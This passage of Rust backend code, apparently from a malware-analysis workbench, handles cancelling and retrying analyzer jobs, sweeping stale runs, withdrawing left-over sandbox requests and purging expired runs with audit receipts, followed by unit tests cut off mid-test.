fn marker_exists(root: Root, hash: &str, suffix: &str) -> bool {
    if !crate::payload_paths::is_valid_hash(hash) {
        return false;
    }
    host().stat(root, &format!("{hash}{suffix}")).map(|entry| !entry.is_dir).unwrap_or(false)
}

/// One `list` per call: a remote spool would otherwise cost one round trip
/// per possible marker suffix.
fn marker_state(root: Root, hash: &str) -> Option<(String, String)> {
    marker_state_with(root, hash, ".request")
}

/// `marker_state` for a marker family other than `.request` (#4225: the
/// statictools requests share the Ghidra spool under `.statictools`).
fn marker_state_with(root: Root, hash: &str, base: &str) -> Option<(String, String)> {
    if !crate::payload_paths::is_valid_hash(hash) {
        return None;
    }
    let names: std::collections::HashSet<String> = host()
        .list(root, &ListFilter { prefix: hash.into(), files_only: true, ..Default::default() })
        .ok()?
        .into_iter()
        .map(|entry| entry.name)
        .collect();
    MARKER_STATES
        .iter()
        .find(|(suffix, _, _)| names.contains(&format!("{hash}{}", suffix.replacen(".request", base, 1))))
        .map(|(_, state, reason)| (state.to_string(), reason.to_string()))
}

pub async fn get_run(
    state: &AppState,
    id: &str,
    owner: &str,
) -> Result<WorkbenchRun, crate::workbench_es::UpdateRunError> {
    crate::workbench_es::update_run(&state.es, id, owner, |run| {
        let (reconciled, changed) = reconcile_run(std::mem::take(run));
        *run = reconciled;
        Ok(changed)
    })
    .await
}

pub async fn child_action(
    state: &AppState,
    run_id: &str,
    analyzer_id: &str,
    action: &str,
    owner: &str,
) -> Result<WorkbenchRun, crate::workbench_es::UpdateRunError> {
    // #3984: a cancel removes the shared host-side request, so it is refused
    // while another run still depends on that request.
    if action == "cancel" {
        if let Some(run) = crate::workbench_es::find_run(&state.es, run_id, owner).await {
            // A held run (APIARY#4674) has made no request yet, so it shares none.
            if let Some(child) = run.children.iter().find(|c| c.analyzer_id == analyzer_id && !run.is_held()) {
                let hash = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                match crate::workbench_es::request_shared_with_other_run(&state.es, run_id, &hash, analyzer_id).await {
                    Ok(false) => {}
                    Ok(true) => {
                        return Err(crate::workbench_es::UpdateRunError::Mutate(
                            "this request is shared with another run and cannot be cancelled here".to_string(),
                        ))
                    }
                    Err(error) => return Err(crate::workbench_es::UpdateRunError::Storage(error)),
                }
            }
        }
    }
    crate::workbench_es::update_run(&state.es, run_id, owner, |run| {
        let (reconciled, _) = reconcile_run(std::mem::take(run));
        *run = reconciled;
        let Some(index) = run
            .children
            .iter()
            .position(|c| c.analyzer_id == analyzer_id)
        else {
            return Err("analyzer not found on this run".to_string());
        };
        if run.is_held() || run.is_starting() {
            // APIARY#4674: no request exists yet, so there is none to remove.
            if action != "cancel" || run.is_starting() {
                return Err("this run of a comparison has not started yet".to_string());
            }
            return cancel_held(run, |child| child.analyzer_id == analyzer_id)
                .then_some(true)
                .ok_or_else(|| "this analyzer has already ended".to_string());
        }
        match action {
            "cancel" => {
                let cancelable = run.children[index].cancelable;
                let queued = run.children[index].state == "queued";
                // A child that has outlived its own queue deadline is stuck by
                // definition, and refusing to cancel it leaves the operator no
                // way out at all. Observed live: a revdeck child sat "queued"
                // for 24 hours against a 30-minute max_queue_age, with
                // updated_at never advancing, because nothing reconciles a run
                // except an explicit fetch of that run -- there is no sweeper.
                // Cancel then compounded it: child_action reconciles first, so
                // the same call moved the child to timed_out and *then*
                // rejected it for no longer being queued.
                let now = chrono::Utc::now().to_rfc3339();
                let child_state = run.children[index].state.clone();
                let expired = child_state != "unknown" && !workbench_domain::is_terminal_state(&child_state)
                    && (now.as_str() > run.children[index].queue_deadline.as_str()
                        || now.as_str() > run.children[index].deadline.as_str());
                if !expired && (!cancelable || !queued) {
                    return Err(format!(
                        "cannot cancel a child in state \"{child_state}\""
                    ));
                }
                let target_hash = if run.children[index].target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    run.children[index].target_hash.clone()
                };
                let Some(root) = marker_root(analyzer_id).filter(|root| host().configured(*root)) else {
                    return Err("analyzer does not support cancellation".to_string());
                };
                match host().remove(root, &format!("{target_hash}.request")) {
                    Ok(()) => {}
                    // No marker left. Normally that means a worker claimed the
                    // request and cancelling would race it -- but once the
                    // child has outlived its deadline, "claimed" has stopped
                    // being a useful story: whatever took it is not coming
                    // back, and the operator still needs the run to end.
                    Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                        if !expired {
                            return Err(
                                "request was already claimed and cannot be cancelled".to_string()
                            );
                        }
                    }
                    Err(error) => return Err(error.to_string()),
                }
                let child = &mut run.children[index];
                child.state = "cancelled".into();
                child.reason = "queued request cancelled".into();
                child.cancelable = false;
                child.retryable = child.attempts <= child.options.retry_limit;
                track_attempts(run, &[]);
            }
            "retry" => {
                let retryable = run.children[index].retryable;
                let attempts_ok =
                    run.children[index].attempts <= run.children[index].options.retry_limit;
                if !retryable || !attempts_ok {
                    return Err("retry limit reached or child is not retryable".to_string());
                }
                // #4221: a URL run has no sample to classify.
                let classification = if run.url.is_some() {
                    workbench_domain::url_classification()
                } else {
                    let payload = resolve_payload(&run.payload_sha256)
                        .map_err(|_| "captured payload not found".to_string())?;
                    crate::payload_paths::classify_captured(&payload).map_err(|e| e.to_string())?.0
                };
                let now = chrono::Utc::now();
                {
                    let child = &mut run.children[index];
                    child.attempts += 1;
                    child.created_at = now.to_rfc3339();
                    child.deadline = (now
                        + chrono::Duration::seconds(child.options.timeout_seconds))
                    .to_rfc3339();
                    child.queue_deadline = (now
                        + chrono::Duration::seconds(child.options.max_queue_age_seconds))
                    .to_rfc3339();
                    child.reason.clear();
                    child.summary.clear();
                    child.result_url.clear();
                    // The earlier attempt keeps these in its own record; this
                    // one has its own clock, job and result (APIARY#4708).
                    child.started_at.clear();
                    child.job.clear();
                    child.result = Value::Null;
                    child.stale = false;
                    child.retryable = false;
                    child.cancelable = false;
                }
                let hash = run.payload_sha256.clone();
                let report = crate::analyzer_readiness::load();
                let admission = crate::run_attempts::admission(&run.children[index], report.as_ref(), now, true);
                crate::run_attempts::open(run, index, admission);
                let mut marker_run = marker_run_of(run);
                marker_run.attempt = run.children[index].attempts;
                let child = &mut run.children[index];
                // No YARA fetch on retry — see this file's module doc
                // comment and fetch_yara_matches' own comment for why.
                if let Err(error) = submit_child(&hash, &classification, child, &[], &marker_run) {
                    child.state = "failed".into();
                    child.reason = error;
                    child.retryable = child.attempts <= child.options.retry_limit;
                    crate::run_attempts::never_started(run, index);
                }
                track_attempts(run, &[]);
            }
            _ => return Err("unknown child action".to_string()),
        }
        workbench_domain::update_run_state(run);
        Ok(true)
    })
    .await
}

/// Cancels the chosen children of a held run. Returns whether any was waiting.
pub(crate) fn cancel_held(run: &mut WorkbenchRun, chosen: impl Fn(&WorkbenchChild) -> bool) -> bool {
    let now = chrono::Utc::now().to_rfc3339();
    let mut changed = false;
    for child in run.children.iter_mut().filter(|c| !workbench_domain::is_terminal_state(&c.state) && chosen(c)) {
        child.state = "cancelled".into();
        child.reason = "cancelled before it started".into();
        child.cancelable = false;
        child.retryable = child.attempts <= child.options.retry_limit;
        child.updated_at = now.clone();
        changed = true;
    }
    if run.children.iter().all(|c| workbench_domain::is_terminal_state(&c.state)) {
        run.set_comparison_stage("cancelled", &now);
    }
    run.updated_at = now;
    workbench_domain::update_run_state(run);
    changed
}

/// The run as a child's request names it.
fn marker_run_of(run: &WorkbenchRun) -> crate::run_options::MarkerRun {
    let mut marker_run = crate::run_options::MarkerRun::new(&run.id, &run.expires_at, chrono::Utc::now());
    marker_run.url = run.url.clone();
    marker_run.tools = run.tools.clone();
    marker_run.owner = run.owner.clone();
    marker_run
}

/// How often the requests of ended runs are looked for.
const WITHDRAW_INTERVAL: std::time::Duration = std::time::Duration::from_secs(60);
/// A request younger than this is left alone: a retry writes its request a
/// moment before the run is stored as waiting again.
const WITHDRAW_MIN_AGE: std::time::Duration = std::time::Duration::from_secs(120);

/// Removes requests whose run has ended without them (apiary-backend#166): a
/// host that was down would otherwise run them when it comes back. It has to
/// run in the service that may write to the request folders; the worker, whose
/// sweep ends such runs, has them read-only.
pub async fn withdraw_loop(state: AppState) {
    let mut ticker = tokio::time::interval(WITHDRAW_INTERVAL);
    ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    loop {
        ticker.tick().await;
        crate::isolate::cycle("workbench-withdraw", withdraw_once(&state)).await;
    }
}

async fn withdraw_once(state: &AppState) {
    for root in sandbox_request_roots() {
        let entries = match host().list(root, &ListFilter::files_with_suffix(".request")) {
            Ok(entries) => entries,
            Err(error) => {
                tracing::warn!(spool = root.env(), %error, "workbench-withdraw: request folder not readable");
                continue;
            }
        };
        for entry in entries.iter().filter(|entry| entry.age().is_some_and(|age| age >= WITHDRAW_MIN_AGE)) {
            let Some(marker) = host().read_json(root, &entry.name, MAX_MARKER_READ_BYTES) else { continue };
            // Read twice: a retry that began after the first read keeps its request.
            let Some(run) = ended_run_of(state, &marker, &entry.name).await else { continue };
            if ended_run_of(state, &marker, &entry.name).await.is_none() {
                continue;
            }
            let result = match host().remove(root, &entry.name) {
                Ok(()) => "success",
                // The host took it up in the meantime.
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => continue,
                Err(error) => {
                    tracing::warn!(run = %run.id, spool = root.env(), %error, "workbench-withdraw: request not removed");
                    "error"
                }
            };
            // The service did it; whose run it was stands beside it.
            state.audit.log(crate::audit::AuditEvent {
                actor_subject: "system".into(),
                actor_username: "workbench-withdraw".into(),
                action: "workbench_request.withdraw".into(),
                fields: vec![run.id, run.owner, root.env().to_string()],
                result: result.into(),
                ..Default::default()
            });
        }
    }
}

/// The run whose ended analyzer left this request. Unknown and unreadable runs
/// keep theirs.
async fn ended_run_of(state: &AppState, marker: &Value, name: &str) -> Option<WorkbenchRun> {
    let run_id = named_run_id(marker)?;
    let run = crate::workbench_es::view_run_in_scope(&state.es, run_id, crate::workbench_es::RunScope::AllAccounts).await;
    let run = run.unwrap_or_else(|error| {
        tracing::warn!(run = %run_id, %error, "workbench-withdraw: run not readable");
        None
    });
    run.filter(|run| request_is_left_over(marker, name, run))
}

/// Whether a request of this run for its target still stands in a request folder.
pub(crate) fn request_waits(run: &WorkbenchRun) -> bool {
    let name = format!("{}.request", run.payload_sha256);
    sandbox_request_roots().into_iter().any(|root| {
        host().read_json(root, &name, MAX_MARKER_READ_BYTES).is_some_and(|marker| named_run_id(&marker) == Some(run.id.as_str()))
    })
}

/// Whether a waiting request belongs to an analyzer of `run` that has ended.
fn request_is_left_over(marker: &Value, name: &str, run: &WorkbenchRun) -> bool {
    named_run_id(marker) == Some(run.id.as_str())
        && name.strip_suffix(".request") == Some(run.payload_sha256.as_str())
        && run
            .children
            .iter()
            .any(|child| marker["route"] == child.analyzer_id.as_str() && workbench_domain::is_terminal_state(&child.state))
}

/// How many runs one pass will reconcile.
///
/// Bounded because "every non-terminal run" is unbounded over time, and an
/// unbounded sweep is the kind of background job that is fine until the day it
/// is not. Oldest-first, so anything skipped is picked up on the next pass
/// rather than starved.
const SWEEP_LIMIT: usize = 200;

fn sweep_interval() -> std::time::Duration {
    let secs = std::env::var("WORKBENCH_RECONCILE_INTERVAL_SECONDS")
        .ok()
        .and_then(|value| value.parse::<u64>().ok())
        .filter(|value| *value > 0)
        .unwrap_or(60);
    std::time::Duration::from_secs(secs)
}

/// Reconcile runs nobody is looking at.
///
/// #1801: `reconcile_run` is correct -- it times out a child that outlives its
/// queue deadline, and there is a test for it -- but it only ever ran inside
/// `get_run` and `child_action`, both request-driven. A run whose worker never
/// reported back therefore sat in its last-written state indefinitely.
/// Measured on a real document: `updated_at` still equal to `created_at` a
/// full day later, against a `queue_deadline` 30 minutes after creation. The
/// timeout that exists to prevent exactly that had never been evaluated.
///
/// Must run on the tier that has the analyzer spool mounts. `marker_state`
/// reads those directories to decide whether a request is still queued,
/// claimed or done; without them every marker lookup returns None and the
/// sweep would conclude the opposite of the truth about every run it touches.
///
/// Reconciles as each run's own recorded owner rather than bypassing the
/// ownership check, so this reuses `update_run`'s optimistic-concurrency path
/// exactly and introduces no second way to write a run.
pub async fn workbench_reconcile_loop(state: AppState) {
    let mut ticker = tokio::time::interval(sweep_interval());
    ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    let mut pass = 0u64;
    loop {
        ticker.tick().await;
        sweep_once(&state).await;
        crate::run_subscriptions::sweep(&state).await;
        if pass.is_multiple_of(60) {
            crate::run_subscriptions::expire(&state).await;
        }
        pass += 1;
        match sweep_expired_runs(&state, chrono::Utc::now()).await {
            Ok(0) => {}
            Ok(deleted) => tracing::info!(deleted, "workbench-retention: deleted expired runs"),
            Err(error) => tracing::warn!(%error, "workbench-retention: sweep failed"),
        }
    }
}

/// Index of purge receipts (#4226): one record per purged run, what was removed.
pub const PURGE_LOG_INDEX: &str = "dashboard-run-purge-log-v1";

fn purge_dry_run() -> bool {
    matches!(std::env::var("RUN_PURGE_DRY_RUN").ok().as_deref().map(str::trim), Some("1" | "true" | "yes"))
}

/// The result file of a hash-keyed analyzer, if any: (root, suffix).
fn hash_result(analyzer: &str) -> Option<(Root, &'static str)> {
    match analyzer {
        "ghidra" => Some((Root::GhidraResults, "_ghidra.json")),
        "revdeck" => Some((Root::RevdeckResults, "_revdeck.json")),
        "statictools" => Some((Root::GhidraResults, "_statictools.json")),
        "cape" => Some((Root::CapeResults, "_cape.json")),
        _ => None,
    }
}

/// What other, still-kept runs reference: (analyzer, hash) pairs and tools.
#[derive(Default)]
pub struct Referenced {
    pub results: std::collections::HashSet<(String, String)>,
    pub tools: std::collections::HashSet<String>,
}

/// #4226: the artifacts an expired run owns. Job-keyed ones (Linux, Windows,
/// Browser-only) always belong to the run. A hash-keyed result (Ghidra,
/// Rev·Deck, statictools, CAPE) belongs to it only when it was written after
/// the child was queued (a result reused from before the run is not the
/// run's) and no other kept run shows it. Tools likewise. Returns the list and
/// a note per artifact left out.
pub fn plan_artifacts(run: &WorkbenchRun, others: &Referenced, completed_at: impl Fn(Root, &str, &str) -> Option<String>) -> (Vec<crate::run_purge::Artifact>, Vec<String>) {
    use crate::run_purge::Artifact;
    let mut artifacts = Vec::new();
    let mut kept = Vec::new();
    for child in &run.children {
        let id = child.analyzer_id.as_str();
        match id {
            "linux-sandbox" if crate::run_purge::is_linux_job_id(&child.job) => artifacts.push(Artifact::LinuxJob { job: child.job.clone() }),
            "windows-sandbox" | "browser-check" if crate::run_purge::is_windows_job_id(&child.job) => {
                artifacts.push(Artifact::WindowsJob { job: child.job.clone() })
            }
            "windows-ghosts" if crate::run_purge::is_ghosts_job_id(&child.job) => artifacts.push(Artifact::GhostsJob { job: child.job.clone() }),
            "linux-sandbox" | "windows-sandbox" | "windows-ghosts" | "browser-check" => {
                if !child.job.is_empty() {
                    kept.push(format!("{id}: job id {} has no known shape", child.job));
                }
            }
            _ => {
                let Some((root, suffix)) = hash_result(id) else { continue };
                let sha = if child.target_hash.is_empty() { run.payload_sha256.clone() } else { child.target_hash.clone() };
                if others.results.contains(&(id.to_string(), sha.clone())) {
                    kept.push(format!("{id}: another kept run shows the same result"));
                    continue;
                }
                match completed_at(root, suffix, &sha) {
                    Some(done) if result_after(&done, &child.created_at) => artifacts.push(match id {
                        "ghidra" => Artifact::GhidraResult { sha256: sha },
                        "revdeck" => Artifact::RevdeckResult { sha256: sha },
                        "statictools" => Artifact::StatictoolsResult { sha256: sha },
                        _ => Artifact::CapeResult { sha256: sha },
                    }),
                    Some(_) => kept.push(format!("{id}: the result predates this run")),
                    None => {}
                }
            }
        }
    }
    // The jobs of attempts a retry replaced (APIARY#4697).
    for attempt in &run.attempt_log {
        if run.children.iter().any(|c| c.job == attempt.job) {
            continue;
        }
        if crate::run_purge::is_linux_job_id(&attempt.job) {
            artifacts.push(Artifact::LinuxJob { job: attempt.job.clone() });
        } else if crate::run_purge::is_windows_job_id(&attempt.job) {
            artifacts.push(Artifact::WindowsJob { job: attempt.job.clone() });
        } else if crate::run_purge::is_ghosts_job_id(&attempt.job) {
            artifacts.push(Artifact::GhostsJob { job: attempt.job.clone() });
        }
    }
    for tool in &run.tools {
        if others.tools.contains(&tool.sha256) {
            kept.push(format!("tool {}: another kept run uses it", tool.name));
        } else {
            artifacts.push(Artifact::Tool { sha256: tool.sha256.clone() });
        }
    }
    artifacts.truncate(crate::run_purge::MAX_ARTIFACTS);
    (artifacts, kept)
}

fn completed_at_on_disk(root: Root, suffix: &str, sha: &str) -> Option<String> {
    match read_named_result(root, suffix, sha) {
        NamedResult::Found(value) => Some(value["completed_at"].as_str().unwrap_or("").to_string()),
        NamedResult::TooLarge { modified, .. } => Some(modified),
        NamedResult::Absent => None,
    }
}

/// The search-index documents of a purged run's artifacts (#4226).
async fn delete_index_docs(state: &AppState, run: &WorkbenchRun, artifacts: &[crate::run_purge::Artifact], receipt: &Value) -> Value {
    use crate::run_purge::Artifact;
    let mut deleted = serde_json::Map::new();
    let mut note = |key: &str, ok: bool| {
        let entry = deleted.entry(key.to_string()).or_insert(json!(0));
        if ok {
            *entry = json!(entry.as_u64().unwrap_or(0) + 1);
        }
    };
    for artifact in artifacts {
        match artifact {
            Artifact::LinuxJob { job } | Artifact::WindowsJob { job } | Artifact::GhostsJob { job } => {
                note("sandbox-analysis-v1", state.es.delete_doc("sandbox-analysis-v1", &format!("sandbox:{job}")).await.is_ok());
            }
            Artifact::CapeResult { sha256 } => note("cape-analysis-v1", state.es.delete_doc("cape-analysis-v1", &format!("cape:{sha256}")).await.is_ok()),
            Artifact::GhidraResult { sha256 } => {
                note("ghidra-analysis-v1", state.es.delete_doc("ghidra-analysis-v1", &format!("ghidra:{sha256}")).await.is_ok());
                // The static tools result of the same sample is another run's, unless it is listed itself.
                let its_files = json!({"bool": {"filter": [{"term": {"sha256": sha256}}], "must_not": [{"term": {"kind": "statictools"}}]}});
                note("ghidra-report-artifacts-v1", state.es.delete_by_query("ghidra-report-artifacts-v1", its_files).await.is_ok());
            }
            Artifact::RevdeckResult { sha256 } => {
                note("revdeck-analysis-v1", state.es.delete_doc("revdeck-analysis-v1", &format!("revdeck:{sha256}")).await.is_ok());
            }
            Artifact::StatictoolsResult { sha256 } => {
                note("ghidra-report-artifacts-v1", state.es.delete_doc("ghidra-report-artifacts-v1", &format!("{sha256}:statictools")).await.is_ok());
            }
            Artifact::Tool { .. } => {}
        }
    }
    // Files a URL run's browser downloaded, as the host removed them.
    for sha in receipt["downloads_removed"].as_array().into_iter().flatten().filter_map(Value::as_str) {
        if crate::payload_paths::is_valid_hash(sha) {
            note("dashboard-payload-inventory-v1", state.es.delete_doc("dashboard-payload-inventory-v1", sha).await.is_ok());
            note("dashboard-payload-bytes-v1", state.es.delete_doc("dashboard-payload-bytes-v1", sha).await.is_ok());
        }
    }
    for share in &run.shares {
        note(crate::run_share_access::ACCESS_INDEX, state.es.delete_doc(crate::run_share_access::ACCESS_INDEX, &share.id).await.is_ok());
    }
    Value::Object(deleted)
}

/// Retention (#4102, #4226): an expired run's artifacts are purged on the host
/// first, by one run-level marker; the run's documents and the run itself are
/// deleted only after the host's receipt verifies that nothing remains. A run
/// with no date (`expires_at` empty) is kept. `RUN_PURGE_DRY_RUN=1` plans and
/// asks the host for a listing only. Returns how many runs were deleted.
pub async fn sweep_expired_runs(state: &AppState, now: chrono::DateTime<chrono::Utc>) -> anyhow::Result<usize> {
    let result = state
        .es
        .search_index(&[crate::workbench_es::RUNS_INDEX], json!({"size": workbench_domain::MAX_RUNS, "query": {"match_all": {}}}))
        .await?;
    let runs: Vec<WorkbenchRun> = result["hits"]["hits"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|hit| serde_json::from_value(hit["_source"].clone()).ok())
        .collect();
    let expired = |run: &WorkbenchRun| {
        !run.expires_at.is_empty()
            && chrono::DateTime::parse_from_rfc3339(&run.expires_at).is_ok_and(|at| at.with_timezone(&chrono::Utc) <= now)
    };
    let mut others = Referenced::default();
    for run in runs.iter().filter(|r| !expired(r)) {
        for child in &run.children {
            let sha = if child.target_hash.is_empty() { run.payload_sha256.clone() } else { child.target_hash.clone() };
            others.results.insert((child.analyzer_id.clone(), sha));
        }
        others.tools.extend(run.tools.iter().map(|t| t.sha256.clone()));
    }
    let dry_run = purge_dry_run();
    let mut deleted = 0;
    for run in runs.iter().filter(|r| expired(r) && workbench_domain::valid_run_id(&r.id)) {
        let state_name = run.purge["state"].as_str().unwrap_or("");
        if state_name.is_empty() || (state_name == "dry-run" && !dry_run) {
            let (artifacts, kept) = plan_artifacts(run, &others, completed_at_on_disk);
            let body = crate::run_purge::run_purge_body(&run.id, &artifacts, dry_run);
            if let Err(error) = host().create_new_with(Root::SandboxRequests, &crate::run_purge::purge_name(&run.id), body.as_bytes()) {
                tracing::warn!(run = %run.id, %error, "workbench-retention: purge request not written; run kept");
                continue;
            }
            let purge = json!({"state": "requested", "requested_at": now.to_rfc3339(), "dry_run": dry_run, "artifacts": artifacts, "kept": kept});
            if let Err(error) = state.es.update_doc(crate::workbench_es::RUNS_INDEX, &run.id, json!({"purge": purge})).await {
                tracing::warn!(run = %run.id, %error, "workbench-retention: purge state not recorded");
            }
            tracing::info!(run = %run.id, artifacts = artifacts.len(), dry_run, "workbench-retention: purge requested");
            // APIARY#4399: the explanations quote the run's traffic.
            if !dry_run {
                if let Err(error) = state.es.delete_by_query("gpu-job-queue", crate::request_explain::jobs_of(&run.id)).await {
                    tracing::warn!(run = %run.id, %error, "workbench-retention: the run's explanations were not removed");
                }
            }
            continue;
        }
        if state_name != "requested" {
            continue;
        }
        let receipt: Value = match host().read(Root::SandboxResults, &crate::run_purge::receipt_name(&run.id), 1 << 20) {
            Ok((body, _)) => serde_json::from_slice(&body).unwrap_or(Value::Null),
            Err(_) => {
                tracing::info!(run = %run.id, "workbench-retention: waiting for the host's purge receipt");
                continue;
            }
        };
        if receipt["run_id"].as_str() != Some(run.id.as_str()) {
            continue;
        }
        let artifacts: Vec<crate::run_purge::Artifact> = serde_json::from_value(run.purge["artifacts"].clone()).unwrap_or_default();
        if receipt["dry_run"].as_bool() == Some(true) {
            let purge = json!({"state": "dry-run", "requested_at": run.purge["requested_at"], "artifacts": artifacts, "kept": run.purge["kept"], "would_remove": receipt["would_remove"]});
            let _ = state.es.update_doc(crate::workbench_es::RUNS_INDEX, &run.id, json!({"purge": purge})).await;
            tracing::info!(run = %run.id, "workbench-retention: dry run listed; run kept");
            continue;
        }
        if receipt["verified"].as_bool() != Some(true) {
            tracing::warn!(run = %run.id, reason = %receipt["reason"], "workbench-retention: host purge not verified; run kept");
            continue;
        }
        let documents = delete_index_docs(state, run, &artifacts, &receipt).await;
        let log = json!({
            "run_id": run.id, "owner": run.owner, "expires_at": run.expires_at, "purged_at": now.to_rfc3339(),
            "artifacts": artifacts, "kept": run.purge["kept"], "host_removed": receipt["removed"],
            "downloads_removed": receipt["downloads_removed"], "documents_deleted": documents,
        });
        if let Err(error) = state.es.index_doc(PURGE_LOG_INDEX, &run.id, log).await {
            tracing::warn!(run = %run.id, %error, "workbench-retention: purge log not written; run kept for the next pass");
            continue;
        }
        // Its notes go with the run (APIARY#4666); first, so a failure keeps both.
        if let Err(error) = state.es.delete_doc(crate::run_notes::NOTES_INDEX, &run.id).await {
            tracing::warn!(run = %run.id, %error, "workbench-retention: notes not deleted; run kept for the next pass");
            continue;
        }
        match state.es.delete_doc(crate::workbench_es::RUNS_INDEX, &run.id).await {
            Ok(()) => deleted += 1,
            Err(error) => tracing::warn!(run = %run.id, %error, "workbench-retention: delete failed"),
        }
    }
    Ok(deleted)
}

async fn sweep_once(state: &AppState) {
    let body = serde_json::json!({
        "size": SWEEP_LIMIT,
        "query": {"bool": {"minimum_should_match": 1, "should": [
            // APIARY#4674: a held run does not change, so it would stay the
            // oldest; run_groups.rs looks after it.
            {"bool": {"must_not": [
                {"terms": {"state": workbench_domain::TERMINAL_STATES}},
                {"terms": {"comparison.stage": ["waiting", "starting"]}}
            ]}},
            // APIARY#4697: ended, but its host has not said yet whether the
            // guest was cleaned up. An hour at most.
            {"term": {"cleanup_pending": true}}
        ]}},
        // Oldest first: the runs most likely to have outlived a deadline are
        // the ones nobody has touched in longest.
        "sort": [{"updated_at": {"order": "asc"}}],
        "_source": ["id", "owner"]
    });
    let result = match state
        .es
        .search_index(&[crate::workbench_es::RUNS_INDEX], body)
        .await
    {
        Ok(value) => value,
        Err(error) => {
            tracing::warn!(%error, "workbench-reconcile: query failed");
            return;
        }
    };

    let targets: Vec<(String, String)> = result["hits"]["hits"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|hit| {
            let source = &hit["_source"];
            let id = source["id"].as_str()?.to_string();
            let owner = source["owner"].as_str().unwrap_or_default().to_string();
            Some((id, owner))
        })
        .collect();
    if targets.is_empty() {
        return;
    }

    let mut changed = 0usize;
    for (id, owner) in &targets {
        // #2181: one run whose stored document panics the reconciler costs
        // itself only. Skipped here means parked in place — a non-terminal
        // run stays non-terminal and oldest-first ordering hands it back to
        // the very next pass (the same retry contract the SWEEP_LIMIT cap
        // already promises), instead of every later run in the batch going
        // unreconciled for as long as that one record exists.
        let reconciled = crate::isolate::item(
            "workbench-reconcile",
            id,
            crate::workbench_es::update_run(&state.es, id, owner, |run| {
                let (reconciled, dirty) = reconcile_run(std::mem::take(run));
                *run = reconciled;
                Ok(dirty)
            }),
        )
        .await;
        match reconciled {
            Some(Ok(_)) => changed += 1,
            // A run that vanished or changed owner mid-sweep is not an error
            // worth shouting about; the next pass sees the current truth.
            Some(Err(crate::workbench_es::UpdateRunError::NotFound)) => {}
            Some(Err(error)) => {
                tracing::warn!(run_id = %id, ?error, "workbench-reconcile: update failed")
            }
            // None: isolate::item already named and logged the panic.
            None => {}
        }
    }
    tracing::debug!(
        scanned = targets.len(),
        reconciled = changed,
        "workbench-reconcile pass complete"
    );
}

#[cfg(test)]
mod tests {

    #[test]
    fn a_host_failed_request_fails_only_its_own_attempt() {
        let marker = json!({"run_id": "run_a", "route": "windows-sandbox", "sha256": "ab"});
        let created = "2026-12-18T13:58:56Z";
        let at = |s: &str| chrono::DateTime::parse_from_rfc3339(s).unwrap().timestamp_millis();
        let written = Some(at("2026-12-18T13:58:56.400Z"));
        assert!(windows_host_failure(&marker, written, "run_a", "windows-sandbox", created).is_some());
        assert_eq!(windows_host_failure(&marker, written, "run_b", "windows-sandbox", created), None);
        assert_eq!(windows_host_failure(&marker, written, "run_a", "browser-check", created), None);
        // A retry of the same run: the earlier attempt's failed marker predates it.
        assert_eq!(windows_host_failure(&marker, written, "run_a", "windows-sandbox", "2026-12-18T14:30:00Z"), None);
        assert_eq!(windows_host_failure(&marker, None, "run_a", "windows-sandbox", created), None);
    }

    #[test]
    fn a_left_over_request_is_removed_and_a_fresh_or_waiting_one_stays() {
        const ENDED: &str = "run_1111111111111111111111111111111111111111111111111111111111111111";
        const WAITING: &str = "run_2222222222222222222222222222222222222222222222222222222222222222";
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("withdraw");
        let write = |hash: &str, run: &str, minutes: u64| {
            let path = dir.join(format!("{hash}.request"));
            std::fs::write(&path, json!({"run_id": run, "route": "windows-sandbox"}).to_string()).unwrap();
            let written = std::time::SystemTime::now() - std::time::Duration::from_secs(minutes * 60);
            std::fs::File::options().write(true).open(&path).unwrap().set_modified(written).unwrap();
            path
        };
        let run = |id: &str, hash: &str, state: &str| {
            let child = WorkbenchChild { analyzer_id: "windows-sandbox".into(), state: state.into(), ..Default::default() };
            serde_json::to_value(WorkbenchRun { id: id.into(), owner: "alice".into(), payload_sha256: hash.into(), children: vec![child], ..Default::default() }).unwrap()
        };
        let (a, b, c) = ("a".repeat(64), "b".repeat(64), "c".repeat(64));
        let left_over = write(&a, ENDED, 30);
        let waiting = write(&b, WAITING, 30);
        let unknown = write(&c, "run_3333333333333333333333333333333333333333333333333333333333333333", 30);
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("WINDOWS_SANDBOX_REQUEST_DIR", &dir) };
        let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let (removed, fresh_stays) = runtime.block_on(async {
            let index = crate::workbench_es::RUNS_INDEX;
            let store = crate::test_store::serve(vec![(index, ENDED, run(ENDED, &a, "timed_out")), (index, WAITING, run(WAITING, &b, "queued"))]).await;
            let state = crate::caller_limits_router_tests::state(&store);
            withdraw_once(&state).await;
            let removed = !left_over.exists();
            let logged = state.audit.read(50).into_iter().find(|event| event["action"] == "workbench_request.withdraw").expect("an action record");
            assert_eq!((&logged["actor_username"], &logged["result"]), (&json!("workbench-withdraw"), &json!("success")));
            assert_eq!(logged["fields"], json!([ENDED, "alice", "WINDOWS_SANDBOX_REQUEST_DIR"]));
            // A retry has just written this one; its run is not stored yet.
            let fresh = write(&a, ENDED, 0);
            withdraw_once(&state).await;
            (removed, fresh.exists())
        });
        unsafe { std::env::remove_var("WINDOWS_SANDBOX_REQUEST_DIR") };
        let kept = waiting.exists() && unknown.exists();
        std::fs::remove_dir_all(&dir).ok();
        assert!(removed && fresh_stays && kept, "{removed} {fresh_stays} {kept}");
    }

    #[test]
    fn only_the_request_of_an_ended_run_is_left_over() {
        let sha = "a".repeat(64);
        let name = format!("{sha}.request");
        let marker = json!({"run_id": "run_a", "route": "windows-sandbox"});
        let run = |id: &str, state: &str| WorkbenchRun {
            id: id.into(),
            payload_sha256: sha.clone(),
            children: vec![
                WorkbenchChild { analyzer_id: "windows-sandbox".into(), state: state.into(), ..Default::default() },
                WorkbenchChild { analyzer_id: "deterministic".into(), state: "completed".into(), ..Default::default() },
            ],
            ..Default::default()
        };
        assert!(request_is_left_over(&marker, &name, &run("run_a", "timed_out")));
        for waiting in ["queued", "claimed", "running", "unknown"] {
